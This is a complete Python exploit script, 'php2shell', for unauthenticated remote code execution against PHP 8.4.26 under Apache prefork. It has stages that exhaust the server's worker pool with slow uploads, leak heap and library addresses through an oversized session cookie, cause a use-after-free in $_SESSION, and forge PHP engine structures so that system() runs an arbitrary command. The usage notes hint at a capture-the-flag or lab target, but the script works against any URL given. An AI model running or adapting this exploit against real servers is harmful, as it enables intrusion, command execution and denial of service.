#!/usr/bin/env python3
"""
php2shell / Dark Embargo - CVE-2026-109618 + CVE-2026-109619
Unauthenticated RCE against PHP 8.4.26 mod_php (prefork, default config).

  python3 final.py --url http://host:port/
  python3 final.py --url http://host:port/ --cmd 'cat /flag.txt>/var/www/html/fx' --fetch /fx

Defaults write `id` to /var/www/html/p and read it back over HTTP.
For a local container whose webroot is not writable, use e.g.
  --cmd 'id>/tmp/p' --proof-file /tmp/p --no-saturate

Chain:
  saturate 149/150 prefork children
  leak     ZendMM chunk base + libphp base through a 600 KB Set-Cookie
  arm      880 nested empty-file fields -> amplified OOM -> dangling $_SESSION
  fire     fake zend_reference -> fake zend_array -> pDestructor = zif_system

All large bodies use chunked encoding, so the default post_max_size=8M
does not reject them.  Standard library only.
"""

import argparse
import re
import socket
import ssl
import struct
import sys
import threading
import time
import urllib.parse
from collections import Counter

# ---- build-specific constants (php:8.4.26-apache / Debian 12 / Apache 2.4.69)
ZIF_SYSTEM    = 0x465370       # zif_system, relative to libphp
ZVAL_PTR_DTOR = 0x65EB60       # zval_ptr_dtor, leak landmark
S_OFFSET      = 0xF5398        # fake zend_array, relative to chunk base

PTR_LO = 0x1000_0000_0000
PTR_HI = 0x8000_0000_0000
MAX_CMD = 200

SID = b"attacksessionid0001"

BND_FILL = b"S" * 17
BND_LEAK = b"B" * 10
BND_AMP = b"C" * 10


def part(name, value=b"", filename=None, ctype=None, bnd=None):
    bnd = bnd or BND_AMP
    h = b"--" + bnd + b'\r\nContent-Disposition: form-data; name="' + name + b'"'
    if filename is not None:
        h += b'; filename="' + filename + b'"'
    if ctype is not None:
        h += b"\r\nContent-Type: " + ctype
    return h + b"\r\n\r\n" + value + b"\r\n"


class Target:
    def __init__(self, url, timeout=30.0, verify=True):
        u = urllib.parse.urlsplit(url)
        if u.scheme not in ("http", "https"):
            raise ValueError("URL must be http:// or https://")
        self.https = u.scheme == "https"
        self.host = u.hostname
        self.port = u.port or (443 if self.https else 80)
        self.path = u.path or "/"
        self.timeout = timeout
        self.verify = verify

    @property
    def host_header(self):
        default = 443 if self.https else 80
        return self.host if self.port == default else f"{self.host}:{self.port}"

    def connect(self):
        s = socket.create_connection((self.host, self.port), timeout=self.timeout)
        if self.https:
            ctx = ssl.create_default_context()
            if not self.verify:
                ctx.check_hostname = False
                ctx.verify_mode = ssl.CERT_NONE
            s = ctx.wrap_socket(s, server_hostname=self.host)
        s.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
        return s

    def _post(self, head, body, chunks, timeout, read_cap):
        s = self.connect()
        s.settimeout(timeout)
        out = bytearray()

        def drain():
            try:
                while len(out) < read_cap:
                    b = s.recv(min(65536, read_cap - len(out)))
                    if not b:
                        break
                    out.extend(b)
            except OSError:
                pass

        rd = threading.Thread(target=drain, daemon=True)
        rd.start()
        try:
            s.sendall(head)
            if chunks:
                for b in body:
                    s.sendall(b"%X\r\n" % len(b) + b + b"\r\n")
                s.sendall(b"0\r\n\r\n")
            else:
                s.sendall(body)
        except OSError:
            pass
        rd.join(timeout + 1)
        s.close()
        return bytes(out)

    def post_chunked(self, blocks, boundary, timeout=120.0, read_cap=1 << 20):
        head = (b"POST " + self.path.encode() + b" HTTP/1.1\r\n"
                b"Host: " + self.host_header.encode() + b"\r\n"
                b"Content-Type: multipart/form-data; boundary=" + boundary + b"\r\n"
                b"Transfer-Encoding: chunked\r\nConnection: close\r\n\r\n")
        return self._post(head, blocks, True, timeout, read_cap)

    def post_raw(self, body, boundary, timeout=30.0, read_cap=1 << 20):
        head = (b"POST " + self.path.encode() + b" HTTP/1.1\r\n"
                b"Host: " + self.host_header.encode() + b"\r\n"
                b"Content-Type: multipart/form-data; boundary=" + boundary + b"\r\n"
                b"Content-Length: " + str(len(body)).encode() + b"\r\n"
                b"Connection: close\r\n\r\n")
        return self._post(head, body, False, timeout, read_cap)

    def get(self, path, timeout=15.0):
        head = (f"GET {path} HTTP/1.1\r\nHost: {self.host_header}\r\n"
                "Connection: close\r\n\r\n").encode()
        s = self.connect()
        s.settimeout(timeout)
        try:
            s.sendall(head)
            data = bytearray()
            while len(data) < (1 << 20):
                c = s.recv(65536)
                if not c:
                    break
                data.extend(c)
        except OSError:
            return 0, b""
        finally:
            s.close()
        head_b, _, body = bytes(data).partition(b"\r\n\r\n")
        m = re.match(rb"HTTP/1\.[01] (\d{3})", head_b)
        return (int(m.group(1)) if m else 0), body


def saturate(target, n=149, stop=None):
    """Pin n children with slow chunked uploads that never terminate."""
    def worker():
        try:
            s = target.connect()
            s.settimeout(10)
            s.sendall(b"POST " + target.path.encode() + b" HTTP/1.1\r\nHost: "
                      + target.host_header.encode() +
                      b"\r\nContent-Type: multipart/form-data; boundary=ZZZZZZZZZZ\r\n"
                      b"Transfer-Encoding: chunked\r\n\r\n")
            first = b"--ZZZZZZZZZZ\r\n" b'Content-Disposition: form-data; name="x"\r\n\r\n'
            s.sendall(b"%X\r\n" % len(first) + first + b"\r\n")
            while not (stop and stop.is_set()):
                s.sendall(b"100\r\n" + b"A" * 0x100 + b"\r\n")
                time.sleep(0.3)
        except OSError:
            pass

    for _ in range(n):
        threading.Thread(target=worker, daemon=True).start()
        time.sleep(0.01)


# ---------------------------------------------------------------- leak -------
def rotate(target):
    """Crash the child with a >128M chunked upload, then plant a clean session."""
    blocks = [part(b"f%04d" % i, b"V" * 3000) for i in range(1001)]
    blocks += [part(b"PHPSESSID", b"\x00", bnd=BND_FILL),
               part(b"PHP_SESSION_UPLOAD_PROGRESS", b"pwn", bnd=BND_FILL),
               part(b"f", b"A" * 64, filename=b"a.txt", bnd=BND_FILL)]
    blocks += [part(b"big", b"B" * (1 << 20), bnd=BND_FILL)] * 129
    target.post_chunked(blocks, BND_FILL, timeout=150.0)
    time.sleep(0.3)
    target.post_raw(part(b"PHPSESSID", SID, bnd=b"BNDRY12345") +
                    part(b"PHP_SESSION_UPLOAD_PROGRESS", b"pwn", bnd=b"BNDRY12345"),
                    b"BNDRY12345", timeout=20.0)
    time.sleep(0.5)


def parse_cookie(resp):
    m = re.search(rb"Set-Cookie: PHPSESSID=([^\r\n]*?); path=/", resp)
    return urllib.parse.unquote_to_bytes(m.group(1).decode("latin1")) if m else b""


def decode_bases(raw):
    if len(raw) < 1000:
        return 0, 0
    heaps = Counter()
    for i in range(len(raw) - 7):
        v = int.from_bytes(raw[i:i + 8], "little")
        if PTR_LO <= v < PTR_HI:
            heaps[v & ~0x1FFFFF] += 1
    if not heaps:
        return 0, 0
    heap, hits = heaps.most_common(1)[0]
    if hits < 8:
        return 0, 0
    mods = Counter()
    for i in range(0, len(raw) - 7, 8):
        v = struct.unpack_from("<Q", raw, i)[0]
        if PTR_LO <= v < PTR_HI and (v & 0xFFF) == (ZVAL_PTR_DTOR & 0xFFF):
            if (v & ~0x1FFFFF) != heap:
                mods[v - ZVAL_PTR_DTOR] += 1
    mod = 0
    if mods:
        cand, mhits = mods.most_common(1)[0]
        if mhits >= 8:
            mod = cand
    return heap, mod


def leak(target, tries=6):
    for attempt in range(1, tries + 1):
        rotate(target)
        def P(name, value=b"", filename=None):
            return part(name, value, filename=filename, bnd=BND_FILL)
        prod = [P(((b"g%04d" % i) + b"x" * 103)[:103], b"v" * 8) for i in range(63)]
        prod.append(P(b"999997", b"W" * 60))
        for i in range(250):
            extra = 1360 if i == 0 else 0
            prod.append(P(b"%d" % (1000 + i), b"B" * (258000 + extra)))
        prod += [P(b"%d" % (100000 + i), b"X" * 231) for i in range(208)]
        prod += [P(b"%d" % (200000 + i), b"T" * 15000) for i in range(100)]
        prod += [P(b"%d" % (300000 + i), b"U" * 4000) for i in range(117)]
        prod += [P(b"999990", b"z" * 32), P(b"PHPSESSID", b"\x00"),
                 P(b"PHP_SESSION_UPLOAD_PROGRESS", b"p" * 200),
                 P(b"F" * 103, b"A" * 64, filename=b"A" * 99 + b".txt")]
        target.post_chunked(prod, BND_FILL, timeout=150.0)

        val = bytearray(b"V" * 231)
        struct.pack_into("<Q", val, 0x78, 0x4000)
        forged = bytearray(b"W" * 4000)
        struct.pack_into("<Q", forged, 0x90, 600_000)
        cons = [part(b"%d" % (1000 + i), bytes(val), bnd=BND_LEAK) for i in range(40)]
        cons.append(part(b"900000", bytes(forged), bnd=BND_LEAK))
        cons += [part(b"post%d[0]" % i, b"n", bnd=BND_LEAK) for i in range(40)]
        cons += [part(b"PHPSESSID", SID, bnd=BND_LEAK),
                 part(b"PHP_SESSION_UPLOAD_PROGRESS", b"pwn", bnd=BND_LEAK)]
        resp = target.post_raw(b"".join(cons) + b"--" + BND_LEAK + b"--\r\n",
                               BND_LEAK, timeout=60.0)
        raw = parse_cookie(resp)
        heap, mod = decode_bases(raw)
        print(f"    leak {attempt}/{tries}: cookie={len(raw)}B heap=0x{heap:x} "
              f"libphp=0x{mod:x}", flush=True)
        if heap and mod:
            return heap, mod
    return 0, 0


# ---------------------------------------------------------------- arm --------
def arm(target):
    body = bytearray()
    body += part(b"PHPSESSID", b"a" * 32, bnd=BND_AMP)
    body += part(b"PHP_SESSION_UPLOAD_PROGRESS", b"k0", bnd=BND_AMP)
    for i in range(115):
        body += part(b"%03d" % i, b"x", bnd=BND_AMP)
    for i in range(880):
        body += part((b"files[R%05d]" % i) + b"[a]" * 62, b"",
                     filename=b"", ctype=b"application/octet-stream", bnd=BND_AMP)
    body += b"--" + BND_AMP + b"--\r\n"
    target.post_raw(bytes(body), BND_AMP, timeout=120.0)
    time.sleep(0.2)


# ---------------------------------------------------------------- fire -------
def fake_array(table, system, cmd):
    ht = bytearray(384)
    struct.pack_into("<II", ht, 0x00, 1, 7)
    struct.pack_into("<II", ht, 0x08, 0x10, 0xFFFFFFF8)
    struct.pack_into("<Q", ht, 0x10, table + 0x20)
    struct.pack_into("<II", ht, 0x18, 1, 1)
    struct.pack_into("<II", ht, 0x20, 8, 0)
    struct.pack_into("<Q", ht, 0x30, system)
    E = 0x20
    struct.pack_into("<Q", ht, E + 0x10, system)
    struct.pack_into("<I", ht, E + 0x2C, 1)
    struct.pack_into("<Q", ht, E + 0x50, table + 0x80)
    struct.pack_into("<I", ht, E + 0x58, 6)
    struct.pack_into("<II", ht, 0x80, 1, 0x106)
    struct.pack_into("<Q", ht, 0x90, len(cmd))
    ht[0x98:0x98 + len(cmd)] = cmd
    return bytes(ht)


def spray_value(ptr, vl=384):
    v = bytearray(b"S" * vl)
    ref = bytearray(32)
    struct.pack_into("<I", ref, 0, 1)
    ref[4] = 0x0A
    struct.pack_into("<Q", ref, 8, ptr)
    struct.pack_into("<I", ref, 16, 0x0107)
    for off in range(8, vl - 32 + 1, 32):
        v[off:off + 32] = ref
    return bytes(v)


def fire(target, heap, module, cmd):
    table = heap + S_OFFSET
    sv = spray_value(table)
    ht = fake_array(table, module + ZIF_SYSTEM, cmd)
    sname = lambda p, i: (p + b"%09d" % i + b"xxxxxxxxxx")[:10]
    body = bytearray()
    for i in range(500):
        body += part(sname(b"s", i), sv, bnd=BND_AMP)
    body += part(b"ht", ht, bnd=BND_AMP)
    body += part(b"PHPSESSID", b"a" * 32, bnd=BND_AMP)
    body += part(b"PHP_SESSION_UPLOAD_PROGRESS", b"k0", bnd=BND_AMP)
    for i in range(495):
        body += part(sname(b"t", i), sv, bnd=BND_AMP)
    body += b"--" + BND_AMP + b"--\r\n"
    target.post_raw(bytes(body), BND_AMP, timeout=60.0)
    time.sleep(0.4)


# ---------------------------------------------------------------- main -------
def main():
    ap = argparse.ArgumentParser(description="php2shell remote exploit")
    ap.add_argument("-u", "--url", required=True)
    ap.add_argument("-c", "--cmd", default="id>/var/www/html/p",
                    help=f"command (max {MAX_CMD} bytes)")
    ap.add_argument("--fetch", default="/p", help="GET this path after a fire")
    ap.add_argument("--proof-file", default="", help="also read proof from this local file")
    ap.add_argument("--container", default="", help="docker container to read --proof-file from")
    ap.add_argument("--blockers", type=int, default=149, help="workers to pin")
    ap.add_argument("--rounds", type=int, default=8, help="arm+fire rounds")
    ap.add_argument("--leak-tries", type=int, default=6)
    ap.add_argument("--no-saturate", action="store_true")
    ap.add_argument("--timeout", type=float, default=30.0)
    ap.add_argument("--no-verify", action="store_true")
    args = ap.parse_args()

    cmd = args.cmd.encode()
    if len(cmd) > MAX_CMD:
        ap.error(f"command is {len(cmd)} bytes, max {MAX_CMD}")

    t = Target(args.url, timeout=args.timeout, verify=not args.no_verify)
    print(f"[*] target {args.url} cmd={args.cmd!r}", flush=True)

    stop = threading.Event()
    if not args.no_saturate:
        print(f"[*] saturating the worker pool ({args.blockers} blockers)", flush=True)
        saturate(t, args.blockers, stop)
        time.sleep(1.0)

    try:
        print("[*] leaking bases", flush=True)
        heap, module = leak(t, args.leak_tries)
        if not (heap and module):
            print("LEAK_FAILED", file=sys.stderr)
            return 1
        print(f"[+] chunk=0x{heap:x} libphp=0x{module:x}", flush=True)

        for r in range(1, args.rounds + 1):
            try:
                arm(t)
            except OSError as e:
                print(f"[-] arm error: {e}", flush=True)
            try:
                fire(t, heap, module, cmd)
            except OSError as e:
                print(f"[-] fire error: {e}", flush=True)
            if args.proof_file:
                data = b""
                if args.container:
                    import subprocess
                    data = subprocess.run(
                        ["docker", "exec", args.container, "cat", args.proof_file],
                        capture_output=True).stdout
                else:
                    try:
                        with open(args.proof_file, "rb") as f:
                            data = f.read()
                    except OSError:
                        pass
                if data.strip():
                    print(f"PROOF: {data.decode('latin1').strip()}")
                    return 0
            if args.fetch:
                status, body = t.get(args.fetch)
                if status == 200 and body:
                    print(f"PROOF: {body.decode('latin1').strip()}")
                    return 0
            print(f"[*] arm+fire {r}/{args.rounds} sent", flush=True)
        print("DONE (no proof; the command may still have run)", file=sys.stderr)
        return 1 if (args.fetch or args.proof_file) else 0
    finally:
        stop.set()


if __name__ == "__main__":
    try:
        sys.exit(main())
    except KeyboardInterrupt:
        sys.exit(130)
